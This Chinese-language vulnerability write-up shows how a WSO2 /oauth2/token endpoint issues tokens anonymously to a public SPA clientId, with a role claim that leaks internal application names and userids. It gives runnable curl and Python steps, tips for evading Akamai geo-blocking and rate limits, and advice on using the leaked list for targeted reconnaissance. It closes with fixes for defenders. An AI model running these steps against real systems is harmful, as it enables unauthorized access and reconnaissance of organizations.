# WSO2 /oauth2/token 匿名 client_credentials（scope=openid）签发超长 token 并泄露内部应用清单

## 结论一句话

公开在 SPA 配置里的 OIDC clientId 被注册成「启用 client_credentials 的 public client（无 secret）」，
且 token 端点不校验 scope 白名单；一次匿名 POST 即签发 token，其 JWT payload 的 `role` 声明
把 subject 的全部授权实体写进去 —— 约 200 个内部 WSO2 应用名 + 内部 userid。
零认证导出生产租户的内部应用/权限模型清单。

## 前置条件

1. 目标存在 WSO2 Identity Server / API Manager，`/oauth2/token` 公网可达
   （常见 `wso2identity.<domain>`、`apim.<domain>`；`/oauth2/*` 常被 Akamai 地域 ACL 拦，
   非目标国出口返回 403 AkamaiGHost —— 先换出口再判断端点是否存在）。
2. 一个公开 clientId，明文出现在 SPA 配置里（`assets/config/environment.json`、
   `app.config.js`、`main.*.js`、`index.html` 内联 `window.__ENV` 等）。
3. 该 client 为 public（无 secret）且启用了 client_credentials grant。

## 复现步骤

### 1) 从 SPA 配置挖 clientId

```bash
curl -sS --noproxy '*' "https://<SPA_HOST>/assets/config/environment.json" \
  | grep -iE 'clientId|client_id|issuer|authority|oidc'

curl -sS --noproxy '*' "https://<SPA_HOST>/" \
  | grep -oiE 'client_?[Ii]d"?[[:space:]]*[:=][[:space:]]*"[^"]+"'
```

### 2) 一击复现（无 secret、无 Cookie、无自定义头）

```bash
curl -sS --noproxy '*' -D hdr.txt -o tok.json -X POST "https://<IDP_HOST>/oauth2/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'grant_type=client_credentials&client_id=<CLIENT_ID>&scope=openid'

wc -c tok.json
head -20 hdr.txt
```

期望：

```
HTTP/1.1 200
Content-Type: application/json

{"access_token":"eyJ4NXQi...","token_type":"Bearer","expires_in":3600}
```

`eyJ4NXQi` 解出来是 `{"xti":...}`，是 WSO2 的 JWT 头特征。

### 3) 解 payload，取 role 清单

```bash
python3 - <<'PY'
import base64, json
t = json.load(open('tok.json'))['access_token']
p = t.split('.')[1]; p += '=' * (-len(p) % 4)
d = json.loads(base64.urlsafe_b64decode(p))
print('len', len(t), 'sub', d.get('sub'), 'aud', d.get('aud'),
      'scope', d.get('scope'), 'userid', d.get('userid'))
r = d.get('role') or d.get('roles') or []
print('roles', len(r))
print('\n'.join(r))
open('roles.txt', 'w').write('\n'.join(r))
PY
```

### 4) 三组对照（决定结论强度）

```bash
# a. scope 未做白名单：换任意非白名单 scope，仍 200，但 token 短得多且无 role
--data 'grant_type=client_credentials&client_id=<CLIENT_ID>&scope=<ANY_NON_WHITELISTED>'

# b. 该 client 是否真免 secret：删掉 client_id 或换别的 clientId
#    期望 401 {"error":"invalid_client"}

# c. token 能不能当真凭据用
curl -sS --noproxy '*' -i "https://<BIZ_HOST>/<api_path>" \
  -H "Authorization: Bearer $(python3 -c 'import json;print(json.load(open("tok.json"))["access_token"])')"
```

## 判据

- HTTP 200 + `access_token` 为 JWT，头段能解出 `{"xti":...}`；
- payload 的 `role`/`roles` 非空，且元素形如 `Application/<app>-<env>`、`Internal/creator`、
  `Internal/everyone`、`admin` → 未授权内部应用/权限模型泄露成立；
- 必须有 a/b 对照，否则不能区分「匿名签发」与「client 本就该公开」这两种情况。

## 拿到清单之后怎么用

- `Application/openid-<name>-prd` 里的 `<name>` 就是 WSO2 里注册的应用名（BFF/API 命名），
  可直接推导子域、网关路径前缀、Swagger 文档位置，转入定向打点；
- `userid` 是内部唯一标识，可用于跨接口关联、账号枚举、审计日志对不上号时的交叉验证；
- 若 token 体积巨大（本例 25509 字节），通常会被前置/CDN 的头长度上限挡住：
  `400 Request Header Or Cookie Too Large`。此时价值在清单本身，不要把它当可用会话吹。

## 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 AkamaiGHost / 静态 Access Denied HTML | 出口国家或 ASN 不对，换目标国出口；不是端点不存在 |
| 401 `invalid_client` | clientId 过期 / 该 client 需要 secret / client_credentials 未启用 |
| 400 `unsupported_grant_type` | 租户关掉了 client_credentials |
| 400 `invalid_scope` | 租户做了 scope 白名单（本例未做） |
| 假 200 / 代理错误页 | 本机 fake-ip 或企业代理：`curl --noproxy '*'`、`requests trust_env=False` |
| 连接被重置 | Akamai 限速，请求间隔 ≥3s |

## 修复建议（给防守方）

1. 门户 SPA 用的 client 只保留 authorization_code + PKCE，关闭 client_credentials；
2. 若确需 client_credentials，必须启用 secret 并做 scope 白名单；
3. token 不要塞 `role` 全量实体（WSO2 侧建议只下发业务所需 claim），否则最普通的
   令牌签发都会变成内部资产目录泄露。